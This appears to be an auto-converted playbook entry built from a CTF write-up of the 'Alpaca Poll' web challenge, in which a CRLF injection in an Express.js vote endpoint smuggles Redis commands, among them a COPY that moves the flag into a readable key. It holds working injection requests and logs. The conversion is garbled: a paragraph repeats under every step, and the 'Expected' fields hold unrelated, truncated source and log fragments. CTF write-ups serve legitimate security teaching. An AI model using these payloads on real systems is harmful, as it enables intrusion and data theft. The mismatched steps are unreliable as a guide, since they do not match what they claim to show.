---
id: challenge-alpaca-poll-9be658
name: Alpaca Poll
description: 42 solves / 146 points Author: @st98 Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [alpaca poll, general, unknown, alpaca, poll]
tools: [burpsuite, python, file, docker]
artifacts: [.gz, .yaml, .json, .conf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-b2408320d3f7
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Alpaca Poll

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-b2408320d3f7.json` (`TECH-1248B9EACF67EEC6`)
**Source validation:** `imported`

## When to use

- Alpaca Poll
- general
- Unknown

## Steps

### 1. Enumeration

Index page: In here, we can vote for our favorite animal. Let's try that! Burp Suite HTTP history: When we click one of those animals, it'll send a POST request to /vote with parameter animal. To have a better understanding in this web application, we should read its source code! In this challenge, we can download a file: After reading the source code a little bit, we can know that: 1. This web application is written in JavaScript with Express.js framework 2. The DBMS (Database Management System

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.01|13:52:22(HKT)]
└> file alpaca-poll.tar.gz
alpaca-poll.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 163840
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.01|13:52:24(HKT)]
└> tar xvzf alpaca-poll.tar.gz
alpaca-poll/
alpaca-poll/compose.yaml
alpaca-poll/web/
alpaca-poll/web/index.js
alpaca-poll/web/package.json
alpaca-poll/web/package-lock.json
alpaca-poll/web/Dockerfile
alpaca-poll/web/static/
alpaca-poll/web/static/style.css
alpaca-poll/web/static/index.html
alpaca-poll/web/static/alpaca.svg
alpaca-poll/web/redis.conf
alpaca-poll/web/.dockerignore
alpaca-poll/web/db.js
alpaca-poll/web/start.sh
```

**Expected:** import { init, vote, getVotes } from './db.js'; [...] const FLAG = process.env.FLAG || '<REDACTED_FLAG>'; [...] await init(FLAG); // initialize Redis ... import net from 'node:net'; function connect() { return new Promise(resolve => { const socket = net.connect('6379', 'localhost', () => { resolve(socket); }); }); } function send(socket, data) { console.info('[send]', JSON.stringify(data)); socket.write(data); return new Promise(resolve => { socket.on('data', data => { console.info('[recv]', JSO

### 2. Enumeration (command 2)

Index page: In here, we can vote for our favorite animal. Let's try that! Burp Suite HTTP history: When we click one of those animals, it'll send a POST request to /vote with parameter animal. To have a better understanding in this web application, we should read its source code! In this challenge, we can download a file: After reading the source code a little bit, we can know that: 1. This web application is written in JavaScript with Express.js framework 2. The DBMS (Database Management System

```bash
const ANIMALS = ['dog', 'cat', 'alpaca'];
export async function getVotes() {
    const socket = await connect();

    let message = '';
    for (const animal of ANIMALS) {
        message += `GET ${animal}\r\n`;
    }

    const reply = await send(socket, message);
    socket.destroy();

    let result = {};
    for (const [index, match] of Object.entries([...reply.matchAll(/\$\d+\r\n(\d+)/g)])) {
        result[ANIMALS[index]] = parseInt(match[1], 10);
    }

    return result;
}
```

**Expected:** import { init, vote, getVotes } from './db.js'; [...] const FLAG = process.env.FLAG || '<REDACTED_FLAG>'; [...] await init(FLAG); // initialize Redis ... import net from 'node:net'; function connect() { return new Promise(resolve => { const socket = net.connect('6379', 'localhost', () => { resolve(socket); }); }); } function send(socket, data) { console.info('[send]', JSON.stringify(data)); socket.write(data); return new Promise(resolve => { socket.on('data', data => { console.info('[recv]', JSO

### 3. Enumeration (command 3)

Index page: In here, we can vote for our favorite animal. Let's try that! Burp Suite HTTP history: When we click one of those animals, it'll send a POST request to /vote with parameter animal. To have a better understanding in this web application, we should read its source code! In this challenge, we can download a file: After reading the source code a little bit, we can know that: 1. This web application is written in JavaScript with Express.js framework 2. The DBMS (Database Management System Documented artifact: GET dog GET cat GET alpaca

**Expected:** import { init, vote, getVotes } from './db.js'; [...] const FLAG = process.env.FLAG || '<REDACTED_FLAG>'; [...] await init(FLAG); // initialize Redis ... import net from 'node:net'; function connect() { return new Promise(resolve => { const socket = net.connect('6379', 'localhost', () => { resolve(socket); }); }); } function send(socket, data) { console.info('[send]', JSON.stringify(data)); socket.write(data); return new Promise(resolve => { socket.on('data', data => { console.info('[recv]', JSO

### 4. Exploitation

Armed with the above information, POST route /vote is vulnerable to CRLF injection. To confirm it, we can setup a local testing environment via Docker: And send the following POST request: Note: %0d%0a is URL encoded CRLF character. Log messages: Yep! We totally injected our own Redis command! Hmm... But how should we exfiltrate the key flag? Maybe we could copy the key flag and overwrite the animal key, such as dog, cat? According to the Redis commands documentation, we can use the COPY command Documented artifact: POST /vote HTTP/1.1 Host: localhost:3000 Content-Type: application/x-www-form-urlencoded Content-Length: 28 animal=dog%0d%0a%0d%0afoobar

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.01|14:20:54(HKT)] └> cd alpaca-poll ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll/alpaca-poll)-[2024.12.01|14:20:57(HKT)] └> docker compose up --build [...] Attaching to alpaca-poll-1 alpaca-poll-1 | [send] "SET dog 2\r\nSET cat 76\r\nSET alpaca 10000\r\nSET flag <REDACTED_FLAG>\r\n" alpaca-poll-1 | [recv] "+OK\r\n+OK\r\n+OK\r\n+OK\r\n" alpaca-poll-1 | server listening on 3000 ... {"dog":6,"cat":10000} ... #!

### 5. Exploitation (command 2)

Armed with the above information, POST route /vote is vulnerable to CRLF injection. To confirm it, we can setup a local testing environment via Docker: And send the following POST request: Note: %0d%0a is URL encoded CRLF character. Log messages: Yep! We totally injected our own Redis command! Hmm... But how should we exfiltrate the key flag? Maybe we could copy the key flag and overwrite the animal key, such as dog, cat? According to the Redis commands documentation, we can use the COPY command

```bash
alpaca-poll-1  | [send] "INCR dog\r\nfoobar\r\n"
alpaca-poll-1  | [recv] ":5\r\n-ERR unknown command 'foobar', with args beginning with: \r\n"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.01|14:20:54(HKT)] └> cd alpaca-poll ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll/alpaca-poll)-[2024.12.01|14:20:57(HKT)] └> docker compose up --build [...] Attaching to alpaca-poll-1 alpaca-poll-1 | [send] "SET dog 2\r\nSET cat 76\r\nSET alpaca 10000\r\nSET flag <REDACTED_FLAG>\r\n" alpaca-poll-1 | [recv] "+OK\r\n+OK\r\n+OK\r\n+OK\r\n" alpaca-poll-1 | server listening on 3000 ... {"dog":6,"cat":10000} ... #!

### 6. Exploitation (command 3)

Armed with the above information, POST route /vote is vulnerable to CRLF injection. To confirm it, we can setup a local testing environment via Docker: And send the following POST request: Note: %0d%0a is URL encoded CRLF character. Log messages: Yep! We totally injected our own Redis command! Hmm... But how should we exfiltrate the key flag? Maybe we could copy the key flag and overwrite the animal key, such as dog, cat? According to the Redis commands documentation, we can use the COPY command Documented artifact: POST /vote HTTP/1.1 Host: localhost:3000 Content-Type: application/x-www-form-urlencoded Content-Length: 43 animal=dog%0d%0a%0d%0aCOPY+flag+cat+REPLACE

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll)-[2024.12.01|14:20:54(HKT)] └> cd alpaca-poll ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-7-(Web)/Alpaca-Poll/alpaca-poll)-[2024.12.01|14:20:57(HKT)] └> docker compose up --build [...] Attaching to alpaca-poll-1 alpaca-poll-1 | [send] "SET dog 2\r\nSET cat 76\r\nSET alpaca 10000\r\nSET flag <REDACTED_FLAG>\r\n" alpaca-poll-1 | [recv] "+OK\r\n+OK\r\n+OK\r\n+OK\r\n" alpaca-poll-1 | server listening on 3000 ... {"dog":6,"cat":10000} ... #!

## Placeholders to review

`HKT`, `ANIMALS`, `GET`, `INCR`, `ERR`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
